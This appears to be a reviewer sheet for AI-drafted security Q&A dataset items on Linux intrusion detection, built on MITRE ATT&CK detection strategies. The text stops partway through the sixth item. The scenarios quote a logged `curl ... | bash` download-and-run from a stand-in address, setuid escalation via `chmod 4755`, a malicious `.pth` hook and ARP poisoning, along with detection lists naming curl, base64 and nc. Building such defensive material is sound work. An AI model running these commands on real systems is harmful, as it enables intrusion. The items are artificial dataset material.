# Review sheet: batch9_linux_network_ai_fixes.jsonl

**Reviewer: Yassin Lahssini** · Draft author: Claude

For each example: read the question and answer, open the source link, and check every claim.
Then fill in the block at the bottom of the example. Keep each answer on the same line.

- `DECISION: approve` means every claim is checked AND the license shown is OK.
- `DECISION: reject` means drop it. `DECISION: fix` means tell Claude what to change.
- Leave DECISION empty to decide later (it stays pending).
- ACCURACY / EVIDENCE / CLARITY: 1-5. Approval needs 4 or more on all three.
- NOTES: what you checked, in your own words (required).

---

## About this sheet (batch 9, revision 1, 2026-12-03)

- These are the 14 rows you marked `fix` (your words: `batch9_linux_network_ai_review.md` and `batch9_review_message_2026-12-03.md`). Each revision is an **AI-generated draft (Claude), pending your review**, made as the smallest change that resolves your point. Same IDs, labels, quotes and leakage keys (same split groups).
- Your 6 approvals (rows 2, 10, 14, 16, 18, 20) are saved (`batch9_approval_2026-12-03.md`).

**Checks Claude ran (actual results, 2026-12-03):**

| Check | Result |
|---|---|
| `candidates.py check` on the 14 revisions | 0 FAIL, 1 FLAG (row 17: same document as `cyber-aipkgverify-001`, same split group) |
| Quotes against the pinned records | 57 of 57 found: 56 word for word, 1 after normalization; quotes unchanged from the first draft |
| Labels, leakage keys | unchanged; labels follow the yes/no rules and each answer opens with the expected word |
| Held-out overlap | no shared document or key; highest similarity 0.007 |
| Dataset check, these 14 alone | 0 FAIL, 3 small-sample warnings (the secure rows were already approved; four "can't tell" answers open alike) |
| Official sources opened by Claude | Python 3.15 `site`; Google Cloud IAM audit logging; Google Cloud OS Login audit logs; AWS CloudTrail Event history; AWS EC2 key pairs (and its key-replacement page). Each matched the claim it supports. |
| Project tests | 199 pass |

**Projection (hypothetical):** if these 14 are approved with their labels, the dataset check over 170 examples (156 current + 14) gives 0 FAIL, 0 WARN.

**Not run:** every scenario test in the answers is proposed only. Links marked "not opened" were not opened by Claude.

## 1. cyber-auditmaint-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0062 Detection Strategy for Disable or Modify Linux Audit System Log](https://attack.mitre.org/detectionstrategies/DET0062)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 1 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- Your request (word for word): Keep the maintenance verdict. Remove the claim that nothing was recorded and the configuration-management log is the only evidence. Check the audit gap and available independent logs. Correct the daemon configuration filename to `/etc/audit/auditd.conf`. The proposed suppression test should require the matching host, approved change, actor, and expected restart. [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html) · [MITRE DET0062](https://attack.mitre.org/detectionstrategies/DET0062/)
- What changed: Removed "nothing was recorded ... the configuration-management log is your only record"; the answer now checks the audit gap and independent logs. Daemon configuration file corrected to `/etc/audit/auditd.conf` (noting the strategy's text says `audit.conf`). The suppression test now requires matching host, approved change, actor and expected restart. Verdict unchanged.
- Suggested verdict label (Claude draft, pending you): secure · yes = problem · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| The auditd daemon configuration file is `/etc/audit/auditd.conf` | [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html) | link you gave; Claude did not open it |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

No, as described this matches the routine exception ATT&CK's detection strategy builds in. DET0062 looks for auditd being stopped or killed, or its rule and configuration files being changed, especially when that lines up with privileged activity and a gap in the audit log. It also tells you to exclude legitimate administrative service stops during system maintenance. Here the stop came from the expected service account, inside the patch window, with a matching ticket, and the rule files did not change.

Keep it that way:
- Alert when auditd stays down longer than the maintenance step needs, or stops outside a window or from another account.
- Compare the audit rules after the restart with your baseline, since the strategy also watches `/etc/audit/audit.rules` and `audit.conf`.
- Remember that nothing was recorded during those three minutes; the configuration-management log is your only record of them.

Test: in staging, stop auditd outside a maintenance window from a different account and confirm the alert fires; repeat inside the window from the service account and confirm it is suppressed.

</details>

### Question

Our SIEM flagged this on a Linux web server: at 02:04 `systemctl stop auditd` ran, and auditd started again at 02:07. The command came from our configuration-management service account during the monthly patch window, the change ticket lists an audit package upgrade on that host, the audit rule files did not change, and the configuration-management run log shows only the package upgrade in those three minutes. Should we treat this as tampering with the audit log?

### Answer

No, as described this matches the routine exception ATT&CK's detection strategy builds in. DET0062 looks for auditd being stopped or killed, or its rule and configuration files being changed, especially when that lines up with privileged activity and a gap in the audit log. It also tells you to exclude legitimate administrative service stops during system maintenance. Here the stop came from the expected service account, inside the patch window, with a matching ticket, and the rule files did not change.

Keep it that way:
- Alert when auditd stays down longer than the maintenance step needs, or stops outside a window or from another account.
- After the restart, compare the audit rules and the daemon configuration (`/etc/audit/auditd.conf`; the strategy's text says `audit.conf`) with your baseline.
- Check the gap itself: what auditd logged around the stop and restart, and independent records such as forwarded syslog, the package manager's log and the configuration-management run log.

Test: in staging, stop auditd from a different account and confirm the alert fires; then confirm suppression only when the host, the approved change, the acting account and a restart within the expected time all match.

### Claims to check against the source

1. **Claim:** Signal: stopping auditd or changing its rules
   **Source says:** "Disabling or modifying the Linux Audit system through process termination (auditd killed), service management (systemctl stop auditd), or tampering with rule/configuration files (/etc/audit/audit.rules, audit.conf)."

2. **Claim:** Correlate with privileged execution and log gaps
   **Source says:** "Defender view: suspicious execution of auditctl/systemctl commands, file modifications to audit rules, or sudden absence of audit logs correlated with privileged execution."

3. **Claim:** Exclude maintenance stops
   **Source says:** "ServiceWhitelist: Exclude legitimate administrative service stops during system maintenance."

4. **Claim:** Correlate in short succession
   **Source says:** "TimeWindow: Correlate suspicious commands, file modifications, and audit log gaps in short succession."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The maintenance exception requires a matching host, change, account, and timely restart. The answer checks independent records and identifies the correct audit daemon configuration file. [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html)
```

---

## 2. cyber-bashhistory-001

**linux_security / intermediate / uncertainty**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0385 Detect Access and Parsing of .bash_history Files for Credential Harvesting](https://attack.mitre.org/detectionstrategies/DET0385)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 3 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- Your request (word for word): Identify `cat` as the reader and Python as its parent. An unexplained job warrants investigation. Preserve the job, script, metadata, and restricted evidence before cleanup. Scope rotation to potentially exposed secrets and avoid copying sensitive history into tickets. [MITRE DET0385](https://attack.mitre.org/detectionstrategies/DET0385/) · [NIST forensic guidance](https://csrc.nist.gov/pubs/sp/800/86/final)
- What changed: `cat` is now named as the reader, with Python as its parent. The triage now treats an unexplained job as needing investigation, preserves the job, script, metadata and restricted evidence before cleanup, keeps history out of tickets, and limits rotation to secrets that could have been exposed. Verdict unchanged.
- Suggested verdict label (Claude draft, pending you): not enough info · yes = problem · — (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| Preserve evidence and metadata before changing a system | [NIST SP 800-86](https://csrc.nist.gov/pubs/sp/800/86/final) | link you gave; Claude did not open it |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

I can't tell yet. ATT&CK's detection strategy for this treats a process outside an interactive shell reading `~/.bash_history` directly as the signal, especially after a user switch or privilege escalation and when followed by writes to new files. Your case has two of those: a non-shell parent reading other users' history, and output written to `/var/tmp`. But a forgotten audit or backup script would look the same, and people do type secrets into commands, so the copy needs protecting either way.

To answer, I would need:
- The cron entry, its owner, when it was added, and the Python script it runs.
- What the file in `/var/tmp` contains, who can read it, and whether anything sends it off the host.
- Whether other hosts run the same job.

Test, for triage: read the script and check the output file's permissions, then search cron and your configuration management for who added the job. If no one can account for it, handle it as credential theft: remove the job and its output, and rotate any secrets found in those histories.

</details>

### Question

auditd on one of our Linux servers shows `cat /home/alice/.bash_history` and `cat /home/bob/.bash_history` running every night at 02:00 as root. The parent process is `python3`, started by cron. Nobody on the current team remembers adding it, and the output goes to a file in `/var/tmp`. Is someone harvesting secrets from shell history?

### Answer

I can't tell yet. ATT&CK's detection strategy for this treats a process outside an interactive shell reading `~/.bash_history` directly as the signal, especially after a user switch or privilege escalation and when followed by writes to new files. Your case has two of those: `cat`, started by a Python process rather than an interactive shell, read other users' history, and output was written to `/var/tmp`. But a forgotten audit or backup script would look the same, and people do type secrets into commands, so the copy needs protecting either way.

To answer, I would need:
- The cron entry, its owner, when it was added, and the Python script it runs.
- What the file in `/var/tmp` contains, who can read it, and whether anything sends it off the host.
- Whether other hosts run the same job.

Test, for triage: an unexplained job like this needs investigating. Before cleanup, preserve the cron entry, the script and the files' metadata, and keep any copy of the output in restricted storage, never pasted into tickets. Then find who added the job. If no one can account for it, remove the job and its output and rotate the secrets in those histories that could have been exposed.

### Claims to check against the source

1. **Claim:** Non-shell process reading bash history
   **Source says:** "A process outside of interactive shell context reads ~/.bash_history directly (e.g., using cat, less, grep), often shortly after privilege escalation or user switch (su/sudo)."

2. **Claim:** Often followed by writes to new locations
   **Source says:** "This may be followed by credential scanning in memory or file writes to new locations."

3. **Claim:** File creation after history access
   **Source says:** "auditd:SYSCALL write or create file after .bash_history access"

4. **Claim:** Scope by privileged or service accounts
   **Source says:** "UserContext: Filter by users with elevated privileges or service accounts"

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The answer identifies `cat` as the reader and Python as its parent. It preserves the job and restricts access to potentially sensitive evidence while the team investigates authorization. [MITRE DET0385](https://attack.mitre.org/detectionstrategies/DET0385/)
```

---

## 3. cyber-sshpost-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 4 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- **Superseded for review (2026-12-03): revision 2 drafted** (`batch9_linux_network_ai_fixes_r2.jsonl`) after your instruction "Make revision 2". Review revision 2; leave this box empty.
- Your request (word for word): Keep the urgent response. Tie the process records to the SSH session and distinguish the observed commands from confirmed download success or script effects. Verify which credential authenticated the session. After bastion enforcement, direct SSH should be denied. Test the post-login analytic separately with synthetic, linked records. [MITRE DET0596](https://attack.mitre.org/detectionstrategies/DET0596/)
- What changed: The process records are now tied to the SSH session, and the answer separates what was observed (commands run) from what is not confirmed (download success, script effects). It asks which credential authenticated the session. After cleanup, direct SSH must be denied; the post-login analytic is tested separately with synthetic, linked records. Urgent response kept.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| Post-login analytic: SSH login followed by suspicious execution (pinned record, quoted) | [MITRE ATT&CK DET0596](https://attack.mitre.org/detectionstrategies/DET0596/) | link you gave; Claude did not open it (the pinned v20.1 record is quoted) |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion, signed in as `admin`, and within half a minute ran a downloaded script, decoded a file and made it executable. Routine admin work doesn't look like that.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Disable the `admin` account's keys, find out how its credential was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, sign in to a staging host and run a harmless command from your suspicious-command list; confirm the alert fires within the window.

</details>

### Question

Our sign-in log shows an SSH login as `admin` on a Linux web server from 203.0.113.77, an address that has never connected before. Within 30 seconds, auditd recorded `curl -s https://203.0.113.77/i.sh | bash`, then `base64 -d` writing a file to `/tmp`, then `chmod +x` on that file. Our admins normally connect through the bastion host. Is this an intrusion?

### Answer

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion and signed in as `admin`, and within half a minute auditd recorded a download piped to `bash`, a decode into `/tmp` and a `chmod +x`. Tie those records to the SSH session, for example by session ID or parent process; they show the commands ran, not yet that the download succeeded or what the script did.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Find which credential authenticated the session (sshd records the key or method), disable it, find out how it was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, try to SSH to a staging host and confirm it is denied. Test the post-login alert separately by replaying synthetic, linked records of a login and a suspicious command in one session, and confirm it fires within the window.

### Claims to check against the source

1. **Claim:** SSH login followed by suspicious execution
   **Source says:** "SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior."

2. **Claim:** Correlation window
   **Source says:** "TimeWindow: Defines correlation window from login to first post-SSH process (e.g., 60s)"

3. **Claim:** Unusual binaries after SSH
   **Source says:** "SuspiciousProcessList: List of binaries considered unusual in SSH context (e.g., nc, base64, bash -i)"

4. **Claim:** Suspicious keywords include curl
   **Source says:** "CommandLineKeywords: Suspicious terms like reverse shells, base64, curl"

5. **Claim:** Accounts of interest
   **Source says:** "UsernameFilter: Accounts of interest for SSH logins (e.g., root, admin)"

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 4. cyber-setuidchmod-001

**linux_security / advanced / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 5 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- **Superseded for review (2026-12-03): revision 2 drafted** (`batch9_linux_network_ai_fixes_r2.jsonl`) after your instruction "Make revision 2". Review revision 2; leave this box empty.
- Your request (word for word): The observed effective UID of 0 supports the incident verdict. Qualify the claim about what happens for every future caller. Preserve the binary’s original ownership, mode, and hash before changing it when feasible. Use synthetic successful permission-change and execution records for the positive test, with a denied permission change as a separate case. [Linux `chmod` semantics](https://man7.org/linux/man-pages/man2/chmod.2.html) · [Linux execution credentials](https://man7.org/linux/man-pages/man2/execve.2.html)
- What changed: The claim about every future caller is qualified (normally runs as root unless a `nosuid` mount or a security module prevents it), and the observed effective UID 0 is kept as the incident evidence. The binary's ownership, mode and hash are preserved before the change where feasible. The test now uses synthetic successful records for the positive case, with the denied `sudo chmod` as a separate case.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| A setuid root binary normally runs with effective user ID 0 unless prevented (for example by `nosuid`) | [Linux execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) | link you gave; Claude did not open it |
| The setuid mode bit | [Linux chmod(2)](https://man7.org/linux/man-pages/man2/chmod.2.html) | link you gave; Claude did not open it |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. The binary now runs as its owner, root, for whoever starts it, and two minutes later `ci-runner` used it to read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Remove the setuid bit, preserve the binary and the logs, and treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: in staging, have a non-administrator account run `chmod 4755` on a test file under a critical path and confirm the alert fires; confirm `ci-runner` can no longer run `sudo chmod`.

</details>

### Question

auditd on a build server shows the CI account `ci-runner` running `sudo chmod 4755 /usr/sbin/backup-helper`, a root-owned binary, at 23:41. Two minutes later, `backup-helper` ran with an effective user ID of 0 while the real user was `ci-runner`, and read `/etc/shadow`. Our CI jobs never change file permissions outside their workspace. Can we ignore this as normal CI activity?

### Answer

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. With that bit set, running a root-owned binary normally gives the process root's effective user ID, unless something such as a `nosuid` mount or a security module prevents it; here the log shows it did: two minutes later it ran with effective user ID 0 for `ci-runner` and read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Where feasible, record the binary's ownership, mode and hash and preserve a copy and the logs, then remove the setuid bit; treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: replay synthetic records of a successful `chmod 4755` on a critical path followed by an execution from it, and confirm the alert fires; as a separate case, confirm `ci-runner` is now denied `sudo chmod`.

### Claims to check against the source

1. **Claim:** Permission utility with suspicious parameters
   **Source says:** "Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent"

2. **Claim:** Followed by use of the modified location
   **Source says:** "(4) Temporal correlation with subsequent file access or process execution from modified locations"

3. **Claim:** 4755 is a suspicious value
   **Source says:** "SuspiciousPermissionValues: Octal permission values indicating potential malicious intent - customize based on organizational security policy (default: 777, 755, 4755, 2755, 1755 for sticky/setuid/setgid)"

4. **Claim:** Critical paths include /usr/sbin
   **Source says:** "CriticalSystemPaths: Linux filesystem paths requiring enhanced permission change monitoring - adapt to environment-specific critical directories (/etc, /usr/bin, /usr/sbin, /var, /opt, /root, /boot)"

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 5. cyber-pthhook-001

**linux_security / advanced / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0258 Linux Python Startup Hook Persistence via .pth and Customize Files (T1546.018)](https://attack.mitre.org/detectionstrategies/DET0258)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 6 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- **Revision 3 drafted (2026-12-03)** after your `fix` recorded in the box below: `batch9_linux_network_ai_fixes_r3.jsonl`. Review it in `batch9_review_form_2026-12-03_r3.md`.
- Your request (word for word): Limit the startup claim to interpreters that process the affected site directory. Check the deployed Python version. Python 3.15 documents changed handling of executable `.pth` lines when a matching `.start` file exists. Keep the observed outbound connections as incident evidence. Use an inert file fixture or synthetic file event to test detection. [Python `site` documentation](https://docs.python.org/3.15/library/site.html)
- What changed: The startup claim is limited to interpreters that process that site directory. The answer asks to check the deployed Python version, since Python 3.15 deprecates executable `.pth` lines and ignores them when a matching `.start` file exists. The outbound connections stay as incident evidence. The detection test uses an inert file or a synthetic file event.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| Executable `.pth` lines run at startup for processed site directories; deprecated in 3.15 and ignored when a matching `.start` file exists | [Python 3.15 `site` documentation](https://docs.python.org/3.15/library/site.html) | opened by Claude on 2026-12-03 (fetched; matches) |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

Yes, this looks like persistence through a Python startup hook. ATT&CK's detection strategy for Linux watches for new or changed `.pth`, `sitecustomize.py` or `usercustomize.py` files in `site-packages` or `dist-packages`, correlated with unexpected interpreter runs and outbound connections started by Python. Python runs `.pth` lines that begin with `import` each time the interpreter starts, so this command runs inside every Python process on the box, including your cron jobs, which matches the new outbound traffic.

What to do:
- Isolate the build box, preserve the `.pth` file and the package, and block the unfamiliar host.
- Remove the package and the hook, and check other hosts and images for the same file.
- Rotate credentials that Python jobs on that box could read, and review recent build outputs.
- Install packages into per-project virtual environments rather than the system interpreter.

Test, after cleanup: create a harmless test `.pth` file in a staging `site-packages` and confirm your file-change alert fires, and that a staging `python3` run no longer contacts the host.

</details>

### Question

After a developer ran `pip install` for a little-known package on a shared Linux build box, a new file `zz_init.pth` appeared in `/usr/lib/python3/dist-packages`. It contains one line starting with `import os;` that runs a command. Since then, every `python3` process on that box, including cron jobs, opens an outbound HTTP connection to an unfamiliar host before doing its normal work. Is this a problem?

### Answer

Yes, this looks like persistence through a Python startup hook. ATT&CK's detection strategy for Linux watches for new or changed `.pth`, `sitecustomize.py` or `usercustomize.py` files in `site-packages` or `dist-packages`, correlated with unexpected interpreter runs and outbound connections started by Python. Interpreters that process that site directory at startup run `.pth` lines beginning with `import`, so the command runs in those Python processes; the outbound connections from every `python3` run, cron jobs included, are your evidence that it did. Check the deployed Python version: Python 3.15 deprecates these lines and ignores them when a matching `.start` file exists.

What to do:
- Isolate the build box, preserve the `.pth` file and the package, and block the unfamiliar host.
- Remove the package and the hook, and check other hosts and images for the same file.
- Rotate credentials that Python jobs on that box could read, and review recent build outputs.
- Install packages into per-project virtual environments rather than the system interpreter.

Test, after cleanup: write an inert test `.pth` file with no `import` line in a staging `site-packages`, or replay a synthetic file event, and confirm your file-change alert fires; confirm `python3` on the cleaned box no longer contacts the host.

### Claims to check against the source

1. **Claim:** Hook files in site-packages or dist-packages
   **Source says:** "Defender observes unauthorized modification or creation of Python hook files such as `.pth`, `sitecustomize.py`, or `usercustomize.py` in Python `site-packages`, `dist-packages`, or user paths."

2. **Claim:** Correlated with interpreter runs and outbound connections
   **Source says:** "This is often correlated with subsequent unexpected interpreter execution (e.g., python3 running without user interaction), changes in interpreter behavior (e.g., malicious imports), and outbound connections initiated from Python."

3. **Claim:** Outbound HTTP from Python
   **Source says:** "NSM:Flow http::request: Outbound HTTP initiated by Python interpreter"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 6 · `cyber-pthhook-001` · start from revision 1. Replace the claim that the outbound connections establish which hook ran with: “The timing and repeated outbound connections make this hook a strong suspect. Check whether the affected interpreter processed this file and whether its command accounts for the destination.” Retain the Python 3.15 qualification about a matching `.start` file and the inert test fixture. [Python ](https://docs.python.org/3.15/library/site.html)`site`[ documentation](https://docs.python.org/3.15/library/site.html)
```

---

## 6. cyber-arpgateway-001

**network_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0387 Detect ARP Cache Poisoning Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0387)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 7 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- Your request (word for word): Scope the verdict to affected hosts’ IPv4 traffic routed through that gateway. The false mapping directs frames to the desktop’s MAC. It does not establish that the desktop forwarded, captured, or modified them. Use a synthetic gateway-mapping change or a recorded sensor trace for the alert test. [MITRE DET0387](https://attack.mitre.org/detectionstrategies/DET0387/) · [RFC 826](https://www.rfc-editor.org/rfc/rfc826)
- What changed: The verdict is scoped to the affected laptops' IPv4 traffic routed through the gateway. The answer says the false mapping sends frames to the desktop but does not by itself show forwarding, capture or changes. The alert test uses a synthetic mapping change or a recorded trace.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| ARP maps IPv4 addresses to hardware (MAC) addresses | [RFC 826](https://www.rfc-editor.org/rfc/rfc826) | link you gave; Claude did not open it |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

No, their traffic now goes to that PC first: this is ARP cache poisoning. ATT&CK's detection strategy flags unsolicited, gratuitous ARP replies that override legitimate IP-to-MAC ownership, and compares the gateway's MAC with an expected baseline; a gateway address mapped to a desktop's MAC is exactly that deviation. With the laptops' caches poisoned, that PC sits in the middle and can read or alter anything that isn't encrypted, such as plain HTTP traffic to internal sites.

What to do:
- Disconnect the PC and preserve it for investigation.
- Clear the ARP caches on affected hosts and confirm the gateway's real MAC is back.
- Turn on your switches' ARP inspection if they support it, and alert when the gateway's MAC differs from its baseline.
- Treat credentials and session cookies sent unencrypted during those ten minutes as exposed.

Test, after cleanup: in an isolated lab VLAN, send gratuitous ARP replies for a test gateway from a test host and confirm the sensor alerts above your threshold.

</details>

### Question

Our network sensor on the office VLAN reports that the default gateway, 192.0.2.1, now resolves to the MAC address of a desktop PC, and that PC has been sending unsolicited ARP replies for the gateway's address every second for ten minutes. Several laptops' ARP caches show the PC's MAC for the gateway. Is the laptops' traffic still going straight to the gateway?

### Answer

No, on the affected laptops, IPv4 traffic routed through the gateway now goes to that PC's MAC first: this is ARP cache poisoning. ATT&CK's detection strategy flags unsolicited, gratuitous ARP replies that override legitimate IP-to-MAC ownership, and compares the gateway's MAC with an expected baseline; a gateway address mapped to a desktop's MAC is exactly that deviation. The false mapping sends those frames to the desktop; on its own it doesn't show that the desktop forwarded, captured or changed them, but anything unencrypted that reached it, such as plain HTTP, could have been read.

What to do:
- Disconnect the PC and preserve it for investigation.
- Clear the ARP caches on affected hosts and confirm the gateway's real MAC is back.
- Turn on your switches' ARP inspection if they support it, and alert when the gateway's MAC differs from its baseline.
- Treat credentials and session cookies the affected laptops sent unencrypted during those ten minutes as possibly exposed.

